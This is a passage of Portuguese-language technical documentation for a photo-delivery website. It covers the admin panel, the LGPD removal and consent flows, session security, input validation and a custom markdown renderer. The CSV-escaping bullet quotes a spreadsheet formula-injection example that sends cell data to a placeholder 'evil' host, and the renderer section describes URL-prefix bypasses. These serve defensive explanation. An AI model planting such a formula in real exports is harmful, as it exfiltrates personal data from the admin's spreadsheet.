- **Card** de cada evento: miniatura, título, uma linha `/slug · dd/mm/aaaa · categoria · prazo dd/mm` (o prazo só enquanto não entregue nem arquivado) e **selos escritos** — status, Atrasado, Destaque, Oculto, Em breve, Privado/Familiar — no lugar da cor de ícones. Dois botões com rótulo, **Editar** e **Galeria** (a [galeria própria](#galeria-própria) do projeto), e o menu **"⋯"**: Destacar/Remover destaque, Ocultar/Mostrar na galeria, Lançar agora… (só no que ainda não foi lançado), Duplicar e, separado, Excluir… (pede digitar o título). O menu é lista suspensa no computador e folha de baixo, com fundo escuro, no celular; no teclado o foco vai ao primeiro item, as setas andam e Esc fecha devolvendo o foco. *Ocultar* é "não listado": a página segue abrindo por link direto.
- **Uma função, dois lados**: `cardProjetoPainel()` desenha o card na primeira pintura (SSR) *e* no navegador — o script da página recebe o código dela por `Function.prototype.toString()`. Por isso ela não pode usar nada de fora (tudo vem pelo parâmetro `h`) nem ter função com nome lá dentro: o esbuild do deploy, com `keepNames`, a embrulharia em `__name(...)`, que existe só no topo do bundle e não no navegador. `tests/painel.test.js` roda o texto injetado isolado e depois da mesma transformação do deploy. Os botões funcionam por delegação (`data-action`/`data-id`), então a lista redesenhada pelo JS usa o mesmo tratador da primeira pintura.
- **Selecionar vários**: caixa de seleção em cada card; escolha uma categoria ou um tipo de acesso e aplique (`POST /api/events/bulk-category` ou `/api/events/bulk-access`) — pede **digitar a quantidade** de eventos afetados.

#### Formulário de evento (criar e editar)

Uma folha por cima da página (`#overlay`/`#sheet`) com os campos em **oito abas** (`role="tab"`), uma à vista por vez: **Básico**, **Fotos**, **Galeria**, **Vídeo**, **Acesso**, **Página**, **Recursos com custo** e **Entre Nós**. Um erro de validação abre a aba do campo e põe o foco nele. "Abrir a página" do projeto fica no topo da folha. Todo rótulo está ligado ao seu campo (`for=`) e "Salvar" fica fixo no rodapé.

- `Esc` fecha, `Ctrl/⌘+Enter` salva, foco preso na folha. Fechar com alterações não salvas (Esc, clique fora ou "Cancelar") pede confirmação ("Descartar alterações?"); fechar após salvar com sucesso não pede. Fechar a aba/navegador com o formulário aberto e sujo dispara o aviso nativo (`beforeunload`). Se a sessão expirar no meio da edição, o rascunho vai para o `sessionStorage` (`fotos:draft`) e volta depois do login.
- **Fotos**: até 6 capas, com pré-visualização; "Escolher do Drive" abre as fotos do projeto numa grade; "Colar vários links" aceita um link do Drive por linha (respeita o limite de 6); links do Drive viram `lh3.googleusercontent.com` ao sair do campo.
- **Duplicar** abre o "novo evento" preenchido com os dados do original — título com sufixo " (cópia)", slug em branco (precisa ser único). A cópia nasce oculta, sem destaque, prazo, senha, lançamento marcado, destaque máximo nem recursos pagos; as fotos ocultas vão junto enquanto a pasta for a mesma.
- Acrescentar um campo mexe em quatro funções do script (`openForm`, `snapshotForm`, `submitForm`, `restoreDraft`) **e** no servidor (`DEFAULT_EVENT`, `normalizeEventFields`): o passo a passo está em `docs/PAINEL.md` §6.4.

#### Seção Pedidos

Pedidos de remoção (LGPD) **agrupados por evento**: cada grupo é um bloco, com os pendentes em cima e os resolvidos recolhidos ("▶ N resolvidas"). Uma foto removida a pedido que ainda aparece em algum projeto fica entre os pendentes, com o selo "Ainda no ar"; fora do ar, mas ainda numa pasta do Drive, o cartão leva ao arquivo. Cada pedido mostra tipo (número, link ou arquivo), identificação, e-mail, telefone, mensagem, data e o estado dos três e-mails (aviso ao dono, confirmação e resolução). **"Marcar como resolvido e avisar por e-mail"** (`PUT /api/removal-requests/<id>/resolve`), depois de uma confirmação, envia o e-mail de resolução ao solicitante — depois de a foto ter sido removida do Drive — e o selo da navegação atualiza sozinho (a contagem é carregada na abertura da página).

#### Seção Métricas

Métricas v2 (#215), de cima para baixo: o **filtro** numa linha só (7, 30 ou 90 dias; um projeto ou todos — o período escolhido volta ao recarregar); os **números do período** (Visitas, Abriram o Drive, Abriram a galeria, Fotos baixadas, Taxa de abertura — Drive ou galeria ÷ visitas —, Hoje), cada um comparado ao período anterior de mesmo tamanho — só quando aquele período inteiro já tinha contagem por dia; o **gráfico de acessos por dia** (Visitas, Abriram o Drive e Abriram a galeria, uma escala só, o pico rotulado, legenda com os totais) com a cruz que mostra o dia no mouse, no toque e no teclado (setas, Home, End, Esc — e cada passo anunciado ao leitor de tela), **"Ver como tabela"** e o CSV da série; o bloco **Fotos baixadas na galeria** (para redes × tamanho máximo, por dia); a **média por dia da semana**; os **modos do portão** (verificação automática, código por e-mail, sem JavaScript) em barras com %; e a **lista de projetos do período**, com a curva das visitas de cada um, que foca os gráficos no projeto ao toque. No fim, o **Total desde o início** (a tabela de antes, ordenável, com o histórico inteiro e o CSV dos totais). Dia de antes do começo da contagem por dia aparece em branco, não como zero. Tudo vem de duas leituras feitas ao abrir a seção (ou em "Atualizar"): `GET /api/metrics` e `GET /api/metrics/diario?dias=180` — trocar o filtro não pede nada ao servidor. Detalhes e decisões em [`docs/PAINEL.md`](./PAINEL.md) §8.

#### Seção Ajustes

Cinco grupos de blocos. Os três da tabela mudam alguma coisa; **Links** (as páginas do site e as de saúde e teste) e **Sobre** (a versão e o que ela trouxe) só mostram:

| Grupo | Bloco | O que faz |
| --- | --- | --- |
| **Site** | Selo de agenda | `PUT /api/settings/agenda` (`{texto}`) — frase curta, até 80 caracteres, no topo da galeria e da /sobre; vazio, o selo some |
| | Categorias | `POST /api/categories` (`{name}`) e `POST /api/categories/delete` (`{name}`; pede digitar o nome da categoria, que é removida de todos os eventos que a usavam). Alimentam os filtros da galeria e do painel e o select do formulário; guardadas na chave KV `categories` — até a primeira alteração valem Formatura / Casamento / Ensaio / Evento / Outro |
| **Dados** | Backup dos dados | `GET /api/backup` retorna `fotos-backup-YYYY-MM-DD.json` (v3: eventos + categorias + solicitações + registro de consentimento, com IP). Não-destrutivo |
| | Exportar planilhas | CSV de consentimentos (do D1, via `/api/consent/export`), de pedidos de remoção e de métricas |
| | Dados de uma pessoa | `POST /api/titular` — procura por nome, e-mail ou telefone nos oito lugares que guardam dado de alguém e prepara a resposta para quem pediu |
| | **Cópias automáticas** *(sensível)* | `GET /api/backup/copias` (ao abrir Ajustes) e `/copias/<dia>`: baixar, ou restaurar pelo mesmo `POST /api/backup/restore`, com a mesma confirmação |
| | **Restaurar backup** *(sensível)* | `POST /api/backup/restore` — pede digitar `RESTAURAR`. Merge inteligente: mesmo `id` é atualizado só se o `updatedAt`/`createdAt` do backup for mais recente. Nada é deletado |
| **Conta** | **Trocar a senha do painel** *(sensível)* | `PUT /api/settings/password` — campos "Nova senha" + "Confirmar senha"; pede digitar `TROCAR`; as outras sessões são revogadas |

Os blocos que mudam dados globais ou a credencial têm borda vermelha e o selo "Pede confirmação digitada" — o que antes era a "zona de perigo", agora no lugar de cada ação.

### Confirmações digitadas

`confirmDialog()` (o diálogo temático do painel — não existe mais `alert()`/`confirm()` nativo) tem o modo "digite para confirmar" (`opts.typeToConfirm`): o botão de confirmar fica desabilitado até o texto digitado bater com o esperado (sem diferenciar maiúsculas, ignorando espaços nas pontas). Exclusões (evento, categoria) pedem o nome exato do item; ações sem um "nome" natural pedem uma palavra fixa (`RESTAURAR`, `TROCAR`) ou a quantidade de itens afetados (aplicar em massa).

### Toast

`toast(msg, 'ok'|'err')` mostra uma caixa no rodapé (acima da barra de baixo no celular) por ~3 s. O resto do retorno de ação: spinner e "Salvando…" no botão do formulário, botões desabilitados enquanto a requisição corre e "Carregando…" nas seções que buscam dados.

### Verificar o painel

- **`tests/painel.test.js`** — o card idêntico no servidor e no navegador (inclusive depois da transformação do deploy), a estrutura (uma nav, seis seções, oito abas, todo `for=` apontando para um campo que existe), os selos e o dado hostil virando texto. O resto do painel é prendido por `tests/rendered-pages.test.js`, `tests/scripts-embutidos.test.js` (lint e tsc do script emitido) e os pares cliente/servidor de `tests/security.test.js`.
- **`npm run verifica:painel`** — o `src/index.js` de verdade num servidor local (`scripts/worker-local.mjs`: KV e Durable Objects em memória, Turnstile e Resend interceptados, qualquer outro host recebe 599; `scripts/node-com-workers.mjs` troca `cloudflare:workers` pelo dublê da suíte), dirigido por um Chromium logado no iPhone (390@3), no Android (360@2) e no computador (1440@1): entrar pelo formulário, filtrar a lista, criar, editar e marcar entregue, ocultar pelo menu, resolver um pedido, as Métricas com série sintética, trocar a senha (a antiga é recusada) e entrar com a nova, baixar o backup (e, com a sessão caída, ir ao login), o "Sair do site?" de Ajustes com texto não salvo, a sessão que cai no meio de uma edição (o rascunho volta, sem o "Sair do site?"), excluir — mais o layout (nada vaza para o lado em nenhuma seção, nem a barra do "Selecionar vários"; alvos de toque de 44 px, campo de 16 px), a seleção em massa só com o que está à vista, a acessibilidade que só o navegador mostra (contorno de foco à vista e sem corte em cada parada do Tab na lista, no formulário, nas Métricas, em Pedidos e em Ajustes; página atrás de diálogo `inert`), nenhum erro de JS nem mensagem de CSP no console (a estrita é a aplicada; vale para todos os roteiros, `scripts/vigia-csp.mjs`), e as chaves que o fluxo gravou no KV. `VERIFICA_PRINTS=<pasta>` salva as capturas. Roda na CI (job *Roteiros no navegador (Chromium)*, desde o #232); detalhes em `docs/PAINEL.md` §15 e `docs/VERIFICACAO.md`.
- **`npm run verifica:envio`** — o mesmo servidor local com a credencial do envio e o Google simulado no `externo`: a página "Mandar suas fotos" no celular, do escolher ao "Pronto", com a rede caindo, a página recarregada no meio e a duplicata de outro aparelho; confere byte a byte o que chegou ao "Drive". Também na CI. Ver [`docs/ENVIO.md`](./ENVIO.md).
- **`npm run verifica:previa`** — o mesmo servidor local com `AMBIENTE = "previa"`: a faixa e o menu **Testes** no celular e no computador (cabe na tela, alvos de 44 px, nada da página cobre o menu aberto), o portão lotado de verdade no servidor, a saída "Voltar tudo ao normal" com o KV fora, o e-mail desviado para o dono e as métricas de exemplo enchendo o gráfico. Também na CI.

---

## Sistema de solicitação de remoção (LGPD)

Fluxo completo:

1. Visitante abre página do projeto, clica "Solicitar remoção de foto" no footer.
2. Modal abre. Visitante escolhe identificação (link da foto na galeria, número da foto ou upload de até 2 MB), escolhe o motivo (sou eu, responsável por um menor, outro: os mesmos da galeria, `src/ui/motivos-remocao.js`), preenche e-mail + telefone (com DDD, 10–13 dígitos) e, se quiser, uma mensagem. Submete.
3. Frontend valida tudo client-side (`/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/` para e-mail, `.replace(/\D/g,'')` para telefone) e faz POST `/api/removal-request` com `fileBase64` se upload.
4. Worker faz rate-limit (20/h por IP), valida tudo de novo server-side, monta o registro, salva no KV **sem** o `fileBase64` (binário só vai no e-mail), e:
   - **E-mail para admin** (`sendRemovalEmail`): tabela com projeto, tipo, identificação, e-mail/telefone, mensagem, data. Se upload, anexa o arquivo.
   - **E-mail para requerente** (`sendConfirmationEmail`): "Solicitação recebida — analisaremos em até 15 dias úteis", com link para WhatsApp e e-mail de suporte. Não repete a mensagem de quem enviou nem a identificação (só se for um número de foto): o endereço é digitado e pode ser de outra pessoa.
5. Admin abre aba "Solicitações", revê, clica "Marcar como resolvido".
6. `handleResolveRequest` envia `sendResolvedEmail` ao requerente ("Sua solicitação foi atendida — a foto foi removida do arquivo público"; no pedido da galeria, "a foto saiu da galeria do site").

Limites:
- Upload máximo: 2 MB raw (~2.73 MB em base64). Acima disso → HTTP 413.
- Armazenamento de solicitações sem teto (uma chave de KV por pedido); o teto de 500 vale só na restauração de um backup, por vez (`removalRequestsLeft`).
- Sem `RESEND_API_KEY`: tudo continua funcionando, só não envia e-mails (status `"skipped: RESEND_API_KEY não configurada"`).

A política de privacidade no modal explicita que e-mail/telefone são usados **apenas** para processar a solicitação, sem compartilhar com terceiros. SLA prometido: 15 dias úteis.

---

## Termos de Uso e autorização de uso de imagem (LGPD)

A página de projeto é, ao mesmo tempo, a **entrega** das fotos e a superfície de **conformidade LGPD**:

- **`/termos`** (`src/ui/terms.js`) traz os Termos de Uso com a **autorização de uso de imagem** (entrega às pessoas do evento + divulgação do trabalho em portfólio/redes, creditando @lucafchala; sem venda a terceiros), fundamentada no art. 20 do Código Civil e no consentimento da LGPD. O responsável é identificado por nome + e-mail (sem CPF/RG públicos); foro de São Paulo/SP.
- **Gate antes do Drive, verificado no servidor**: ao clicar em "Acessar fotos", o visitante passa por uma verificação Turnstile (managed, sem atrito) e marca **uma caixa** aceitando os Termos / autorizando o uso da imagem. O link real do Drive só é liberado depois que `POST /api/drive-link` valida o token do Turnstile **no servidor** (fail-closed — token inválido/ausente = 403, sem link) + o aceite — não é mais um gate cosmético: os links não existem em lugar nenhum do HTML/JS público antes disso. Opcionalmente informa o nome. Se um bloqueador de anúncios impede o Turnstile (ou o JS está desativado), um aviso pede para desativá-lo; o acesso ainda é possível por um caminho intencionalmente mais fraco (sem captcha, rate-limit próprio mais restritivo, aceite gravado com `turnstile_ok=0`) — decisão consciente para não travar a entrega a esse público, documentada em `SECURITY.md`. Quem tem o Turnstile **carregado mas falhando** (VPN, bloqueador que quebra o desafio) ou esgotou as tentativas num pico vê a opção de **receber um código por e-mail** — só nesses casos: ela fica escondida enquanto o gate funciona, e mesmo na caixa de erro só aparece quando o erro é um bloqueio que o código resolve (403, 429, 5xx, rede), nunca num 404 (`/api/drive-code`): mesmo aceite, código de 6 dígitos válido por 15 min só para aquele projeto, e-mail não guardado, aceite gravado com `turnstile_ok=2`. Uma vez que um visitante legítimo recebe o link, ele continua compartilhável (isso é inerente ao compartilhamento do Drive, não uma falha).
- **Registro do aceite** (`POST /api/drive-link` → D1, no mesmo request que libera o link): o Worker grava uma linha em `image_use_consent` com data/hora, evento, versão dos Termos + **hash SHA-256 do texto exato**, resultado do Turnstile e contexto técnico (IP, geo/ISP via `request.cf`, navegador, idioma, referrer) — comprovação para eventual disputa. Non-blocking (`ctx.waitUntil`); sem D1 provisionado, é no-op (o gate continua funcionando normalmente).
- **Transparência e retenção**: a Política de Privacidade (`/privacidade`) lista os campos registrados; o cron diário apaga registros com mais de **5 anos**. O admin exporta tudo em CSV pela aba Config.

> Redigido com auxílio de IA, sem revisão jurídica — decisão do responsável (29/10/2026).

---

## Autenticação e segurança

### Hash de senha (`utils.js`)

```js
hashPassword(password, saltHex?, iterations = 100_000)
// → "pbkdf2:100000:<32 hex salt>:<64 hex hash>"
```

Web Crypto puro: `importKey('PBKDF2')` + `deriveBits({ name:'PBKDF2', hash:'SHA-256', salt, iterations })` → 256 bits hex.

`verifyPassword(password, stored)`:
- Se `stored` começa com `pbkdf2:`, re-hash com mesmo salt/iter e compara em tempo constante (`timingSafeEqual`).
- Caso contrário, assume SHA-256 legado e migra automaticamente no próximo login bem-sucedido (`handleLogin` salva novo hash PBKDF2).

### Sessão

- `generateToken()` → 32 bytes random hex (64 chars).
- Salva em `admin_session:<token>` como JSON `{ v, createdAt, lastSeen, fp }`
  com TTL 86400 (24 h). O formato legado — a string `"valid"`, sem
  metadado — é recusado e apagado desde o #197: com o teto de 24 h, nenhuma
  sessão legítima assim existe mais.
- Cookie: **`__Host-session`**`=<token>; Path=/; HttpOnly; Secure; SameSite=Strict; Max-Age=86400`.
  O prefixo `__Host-` não é cosmético: o browser só grava um cookie com esse
  nome se ele vier `Secure`, com `Path=/` e **sem** `Domain`. Isso impede que
  qualquer outro host de `lucafchala.com` — um subdomínio comprometido, um CNAME
  órfão apontando para serviço de terceiro — plante ou sobrescreva a sessão
  deste site. É a fixação de sessão por vizinho de domínio que o
  `SameSite=Strict` sozinho não cobria.
- `verifySession(env, request)` só aceita `__Host-session` (o `session=` legado saiu no #197) e encerra a sessão
  por **três** motivos: expiração absoluta (24 h, TTL do KV), **inatividade**
  (2 h) e **divergência do cliente** (hash do User-Agent). O IP fica fora do
  vínculo de propósito — celular troca de IP entre 4G e Wi-Fi o tempo todo, e
  amarrar a sessão a ele deslogaria o admin no meio de uma edição.
- O `lastSeen` é reescrito no máximo a cada 10 min. Sem essa trava, o painel
  (que faz várias chamadas por tela) consumiria a cota de escrita do KV — 1000/dia,
  compartilhada com eventos, sessões e consentimento.
- Logout deleta a chave do KV, expira **os dois** nomes de cookie e envia
  `Clear-Site-Data: "storage"`, com o `"cache"` à parte, em segundo plano
  (`/api/limpa-cache`, 6.35.3; nunca `"cookies"`, que valeria para o
  domínio inteiro e derrubaria a sessão dos sites irmãos) — sem isso, "sair" num
  computador emprestado deixa a última tela do painel recuperável pelo botão
  voltar. A resposta é uma página 200 que segue sozinha para `/dashboard`
  (`respondeLimpando`, a mesma de "Sair deste aparelho"), e não um 302: o Safari
  ignora esse cabeçalho num redirecionamento (6.35.2).
- Trocar a senha revoga todas as **outras** sessões, mantendo a de quem trocou.

### Comparação em tempo constante

`timingSafeEqual(a, b)` faz XOR byte a byte sem early-return. Usado para comparar hashes.

### Headers de segurança em toda resposta HTML

Já listados em [Rotas HTTP](#rotas-http) — `nosniff`, `frame DENY`, `Referrer-Policy strict-origin-when-cross-origin`, e `upgrade-insecure-requests`.

### Validação de entrada

- Slugs: `^[a-z0-9][a-z0-9-]*[a-z0-9]$|^[a-z0-9]$`, ≤ 60 chars.
- E-mails: regex `^[^\s@]+@[^\s@]+\.[^\s@]{2,}$`.
- Telefones: 10–13 dígitos depois de remover não-numéricos.
- Datas: `^\d{4}-\d{2}-\d{2}$` (ou descarta).
- Status: whitelist `['em-edicao','em-revisao','entregue','arquivado']`.
- Method de remoção: whitelist `['number','url','upload']`.
- Strings: todas truncadas com `.slice(0, N)` antes de salvar.
- URLs: `toHttps()` reescreve `http://` para `https://`.
- HTML: `escape()` em `utils.js` faz `& < > " '` → entidades, aplicado em **todo** valor de usuário antes de interpolar em template.
- CSV: `csvCell()` neutraliza `=` `+` `-` `@` TAB e CR iniciais. Não é
  paranoia — o export de consentimentos carrega `consenter_name`, `user_agent` e
  `referrer`, todos controlados pelo visitante, e Excel/Sheets executam uma
  célula que começa com esses caracteres. `=HYPERLINK("https://evil/?x="&A1,…)`
  atravessaria a citação do CSV (aspas são citação, não escape de fórmula) e
  rodaria na planilha do admin, com a base de dados pessoais aberta na frente.
- Nome de arquivo: `sanitizeFilename()` tira travessia de caminho, CR/LF (que
  forjaria o cabeçalho MIME do anexo) e dupla extensão (`foto.jpg.exe`).
- No JPEG, o que vem depois do fim da imagem (Motion Photo, segunda imagem) é cortado antes do anexo.
- Imagem enviada: além do sniff de magic bytes, `stripImageMetadata()` remove
  EXIF/GPS/XMP de JPEG, PNG, WebP e GIF **antes** de a foto virar anexo de
  e-mail; em HEIC/AVIF, onde apagar os bytes moveria a imagem e invalidaria os
  deslocamentos da tabela `iloc`, os metadados são **zerados no lugar**. Quem
  manda uma foto pedindo remoção não está oferecendo as coordenadas de onde ela
  foi tirada. O portão é a própria limpeza: o que não sai comprovadamente limpo
  é recusado com orientação, não anexado.
- Restore de backup: `sanitizeRestoredRequest()` e `mergeRestore()` filtram por
  chave, tipo e tamanho, e um evento sem `id` ou `slug` utilizável não entra.
  Era o único caminho que gravava em KV sem passar pelo normalizador de eventos.

### `ctx.waitUntil`

Usado em `handleEventPage` para incrementar `views:<slug>` sem bloquear a resposta. Se o incremento falhar, o visitante não percebe — e a falha entra no registro de degradações (`noteDegraded`), que o `/api/healthz` publica.

---

## Conformidade legal (LGPD)

A face pública disso é a **Central de Transparência** em
[`/legal`](https://fotos.lucafchala.com/legal) (também em `/compliance`): reúne
privacidade, termos, política de segurança, o resumo do que é feito com cada
dado, os canais de contato e a documentação abaixo. É o que permitiu o rodapé
ter **um** link jurídico em vez de dois, sem esconder nada.

O pacote completo está em [`docs/legal/`](./legal/). Ele foi escrito
**lendo o código**, não presumindo o que o código deveria fazer — cada medida
citada aponta para a função que a implementa.

| Documento | O que é |
| --- | --- |
| [`ROPA.md`](./legal/ROPA.md) | Registro das operações (art. 37): cada dado, origem, base legal, retenção, destino |
| [`RIPD.md`](./legal/RIPD.md) | Relatório de impacto (art. 38): 8 riscos com probabilidade, impacto, mitigação e risco residual |
| [`LIA.md`](./legal/LIA.md) | Teste de legítimo interesse (art. 10) em três etapas |
| [`transferencia-internacional.md`](./legal/transferencia-internacional.md) | Art. 33 — **todos** os operadores ficam nos EUA |
| [`politica-de-retencao.md`](./legal/politica-de-retencao.md) | Prazos, o cron que executa, e como verificar que executou |
| [`direitos-do-titular.md`](./legal/direitos-do-titular.md) | Art. 18: canais, prazos, confirmação de identidade, modelos |
| [`plano-resposta-incidentes.md`](./legal/plano-resposta-incidentes.md) | Art. 48: primeiras horas, critério de comunicação, comandos de contenção |
| [`politica-seguranca-informacao.md`](./legal/politica-seguranca-informacao.md) | Art. 46: cada medida com o ponteiro para o código |
| [`termo-autorizacao-uso-imagem.md`](./legal/termo-autorizacao-uso-imagem.md) | Modelos para assinatura: adulto, responsável por menor, instituição |
| [`checklist-conformidade.md`](./legal/checklist-conformidade.md) | Estado item a item e o que fazer, em ordem |

### O ponto que o código não resolve

O RIPD conclui que o maior risco residual do sistema **não é técnico**: é a
ausência de **autorização de uso de imagem assinada pelo responsável legal**
para crianças e adolescentes (art. 14 da LGPD). Eventos escolares e formaturas
envolvem menores, e o aceite de uma caixa no site é prova frágil de
consentimento parental — quem marcou pode não ser o responsável.

Nenhuma medida no Worker alcança isso, porque a coleta acontece no evento ou no
contrato com a escola. Os modelos prontos estão em
[`termo-autorizacao-uso-imagem.md`](./legal/termo-autorizacao-uso-imagem.md);
o caminho de menor atrito é o Modelo 3, anexado ao contrato com a instituição.

> Redigido com auxílio de IA, sem revisão jurídica — decisão do responsável (29/10/2026).

---

## Páginas dos documentos legais

Todo documento de conformidade tem **página própria no site**, em
`/legal/<slug>`. Nenhum deles manda o visitante para fora.

### Por que não linkar o repositório

Era assim antes, e estava errado por três motivos que só aparecem quando você
tenta ler de verdade:

1. **Mandar alguém para outro serviço para ler a política que rege os dados
   dele é o oposto de transparência.** A pessoa cai numa interface que não é a
   nossa, com barra de navegação de outro produto, e precisa entender o que é
   um repositório para se orientar.
2. **Markdown no GitHub em celular é ruim** — tabela estoura, o tema não
   acompanha o do site, e o rodapé com os canais de contato some.
3. **Um link externo é um ponto de falha fora do nosso controle.** Se o repo
   for renomeado, movido ou fechado, a página de conformidade fica com links
   mortos — justamente a página cuja promessa é estar correta.

A regra hoje é explícita e verificada pela CI: **só o link "Código-fonte" do
rodapé aponta para o GitHub.**

### Como o texto chega até a página

O markdown continua sendo a fonte da verdade. Um Worker não tem sistema de
arquivos, então o conteúdo precisa estar no bundle — e a alternativa (manter o
texto duplicado à mão num arquivo `.js`) divergiria na primeira edição.

```
docs/legal/*.md ─┐
                 ├─► scripts/build-legal-docs.mjs ─► src/content/legal-docs.js ─► docHTML()
SECURITY.md ─────┘        (npm run build:legal)          (gerado, commitado)
```

- `src/content/legal-docs.js` é **gerado**. Não edite à mão.
- Depois de mexer em qualquer `.md`, rode `npm run build:legal` e commite.
- A CI regenera e compara (`git diff --exit-code`). Editar um documento sem
  regenerar **derruba o build** — sem isso, a página publicada mostraria um
  texto diferente do documento oficial, que é a pior divergência possível
  justamente aqui.

O script também é onde vivem o **slug**, o **título**, o **resumo** e a
**etiqueta** de cada documento. A mesma lista alimenta a Central de
Transparência, as rotas e o sitemap — uma cópia a mais divergiria no primeiro
documento novo.

### Slugs

| Rota | Origem |
| --- | --- |
| `/legal/politica-de-seguranca` | `SECURITY.md` |
| `/legal/registro-de-operacoes` | `docs/legal/ROPA.md` |
| `/legal/relatorio-de-impacto` | `docs/legal/RIPD.md` |
| `/legal/legitimo-interesse` | `docs/legal/LIA.md` |
| `/legal/politica-de-retencao` | `docs/legal/politica-de-retencao.md` |
| `/legal/transferencia-internacional` | `docs/legal/transferencia-internacional.md` |
| `/legal/direitos-do-titular` | `docs/legal/direitos-do-titular.md` |
| `/legal/resposta-a-incidentes` | `docs/legal/plano-resposta-incidentes.md` |
| `/legal/seguranca-da-informacao` | `docs/legal/politica-seguranca-informacao.md` |
| `/legal/autorizacao-de-imagem` | `docs/legal/termo-autorizacao-uso-imagem.md` |
| `/legal/eca-digital` | `docs/legal/avaliacao-eca-digital.md` |
| `/legal/declaracao-de-acessibilidade` | `docs/legal/declaracao-de-acessibilidade.md` |

O checklist de conformidade e o `README.md` da pasta ficam só no repositório.

Os slugs são **contrato público**: aparecem no sitemap e podem ter sido salvos
por alguém. Renomear um quebra links de fora — se precisar, mantenha o antigo
redirecionando.

### O renderizador (`src/ui/markdown.js`)

Subconjunto próprio de Markdown, não uma biblioteca. Uma dependência completa
traria um parser grande, superfície de XSS conhecida e atualizações a
acompanhar — tudo para renderizar doze arquivos que nós mesmos escrevemos.

**A regra que sustenta a segurança dele: escapar PRIMEIRO, formatar DEPOIS.**
Todo texto passa por `escape()` antes de qualquer regex de formatação rodar.
Assim um `<script>` no markdown já é `&lt;script&gt;` quando as regras inline
agem, e nenhuma delas consegue reconstituir uma tag. A ordem inversa —
formatar e depois tentar limpar — é exatamente como sanitizadores de markdown
costumam falhar.

Suporta: títulos (com âncora e índice automático), parágrafos, listas
ordenadas e não ordenadas (com lista ou bloco de código dentro da entrada, e a
numeração do documento), tabelas, blocos de código cercados, citações
(recursivas — os avisos e os modelos de termo são citações com títulos e
tabelas dentro), `**negrito**`, `*itálico*`, `` `código` ``, links, endereço
solto (`<https://…>`) e o escape com barra (`\_`).

Tabela e bloco de código rolam na própria caixa, então saem com `tabindex="0"`:
sem isso, quem usa teclado não vê as últimas colunas. A tabela leva também um
nome (número e título da seção), e o cabeçalho todo vazio das fichas de duas
colunas não vira linha.

#### O que ele faz com cada link

| Destino no markdown | Vira |
| --- | --- |
| `./ROPA.md`, `../../SECURITY.md` | `/legal/<slug>` correspondente |
| `https://fotos.lucafchala.com/x` | `/x` (relativo, não sai e volta) |
| `https://` externo | mantido, com `target="_blank" rel="noopener noreferrer"` |
| `mailto:` | mantido |
| `#ancora` | mantido |
| **`github.com` (qualquer)** | **rebaixado a texto puro** |
| `./TODO.md`, `../../LEGAL.md`, `.js`… | rebaixado a texto puro |
| `javascript:`, `data:`, `http:` | rebaixado a texto puro |

"Rebaixado a texto puro" significa que o rótulo continua legível e só o link
some. Isso cumpre a regra do GitHub **sem depender de alguém revisar cada
markdown antes de publicar**, e evita link morto numa página institucional.

#### Duas decisões que parecem contraditórias e não são

**O host do próprio site é comparado com `new URL()`, e não com
`startsWith()`.** A primeira versão fazia
`href.startsWith('https://fotos.lucafchala.com')` e fatiava o resto. Isso
aceita `https://fotos.lucafchala.com.exemplo.com/x` (subdomínio de outra
pessoa) e `https://fotos.lucafchala.com@exemplo.com/x` (o nosso nome como
*userinfo* antes do `@`): dois hosts de terceiros que só *começam* com o nosso
nome. O corte devolvia algo como `.exemplo.com/x`, que o navegador lê como
caminho relativo. Comparar URL por prefixo de string é o mesmo erro que, em
outro ponto de qualquer código, vira redirecionamento aberto — o parser não o
comete. Achado pelo CodeQL, não pela revisão manual.

**Mas a regra do GitHub continua sendo uma substring**, de propósito. As duas
checagens têm sinais opostos: reconhecer "é o nosso site" é uma **permissão**,
onde alcance a mais deixa passar host alheio; barrar GitHub é uma **negação**,
onde alcance a mais no máximo rebaixa a texto um link que talvez pudesse ficar.
Errar para o lado seguro é lados diferentes em cada caso.

**O destino é desescapado em uma passada só.** Ele chega já escapado (a regra
"escapar primeiro") e precisa voltar ao original para ser analisado. Feito em
`replace` encadeados — `&amp;` → `&`, depois `&quot;` → `"` — o texto
`&amp;quot;` perde duas camadas em vez de uma e vira aspas de verdade: o
caractere que fecha o atributo `href`. O `escape()` da emissão ainda seguraria
a fuga, mas segurança que depende só do último passo quebra no dia em que
alguém mexe no último passo. Uma passada única (`/&(?:amp|quot|#x27|lt|gt);/g`)
nunca reexamina o que acabou de produzir, e o problema deixa de existir em vez
de ficar contido.

### Detalhes da página (`src/ui/doc.js`)

- **Índice lateral** gerado dos `##`/`###`, mostrado a partir de 3 seções.
- **Navegação anterior/próximo** na ordem da Central — ler conformidade é
  navegação sequencial mais vezes do que se imagina.
- **Um título só**: o `#` do próprio documento vai para o topo da página, no
  lugar do nome curto do menu.
- Tabelas rolam dentro do próprio contêiner (`overflow-x`), então documento com
  tabela larga não empurra a página no celular. Endereço ou linha de assinatura
  comprida quebra (`overflow-wrap: break-word`, e não `anywhere`, que espremeria
  as colunas das tabelas).
- Link no meio do texto é sublinhado: só a cor dava 1,7:1 com o texto ao lado.
- `.doc a code{color:inherit}`: vários links têm o nome do arquivo como rótulo,
  e o rótulo é código inline. Sem essa regra a cor de `<code>` vence a do link
  e ele fica com cara de texto morto.

---

## E-mails transacionais (Resend)

Os templates inline em `utils.js`, todos com `<div style="...">` (CSS inline porque clientes de e-mail são casos especiais):

| Função | Quando | Destinatário | Assunto |
| --- | --- | --- | --- |
| `sendRemovalEmail` | Nova solicitação de remoção | `env.ADMIN_EMAIL` | `🗑 Remoção solicitada — <título>` |
| `sendPedidosParadosAlert` | Pedido de remoção parado, ou foto removida que ainda aparece (cron das 12:00 UTC, no máximo um por dia) | `env.ADMIN_EMAIL` | `<n> pedidos de remoção esperando resposta`, `Prazo vencido · …` ou `Foto removida a pedido ainda aparece no site` |
| `sendVoltaramAlert` | O arquivo de uma foto removida a pedido voltou a uma pasta do Drive e foi ocultado (6.27.0; no máximo 5 por dia, `VOLTARAM_AVISO_DIA`) | `env.ADMIN_EMAIL` | `Foto removida a pedido voltou à pasta do Drive` |
| `sendConfirmationEmail` | Mesma solicitação, confirmação automática | `req.email` (do requerente) | `Solicitação recebida — <título>` |
| `sendResolvedEmail` | Admin marca como resolvido | `req.email` (do requerente) | `Solicitação atendida — <título>` |
| `sendSupportEmail` | Formulário de `/suporte` enviado | `env.ADMIN_EMAIL` (com `reply_to` do remetente) | `📬 Suporte[ — <nome>]` |
| `sendDriveCodeEmail` | Visitante pede o código de acesso (`/api/drive-code`) | o e-mail digitado | `<código> é o seu código — <título>` (sem link do Drive: ele só sai pelo gate) |

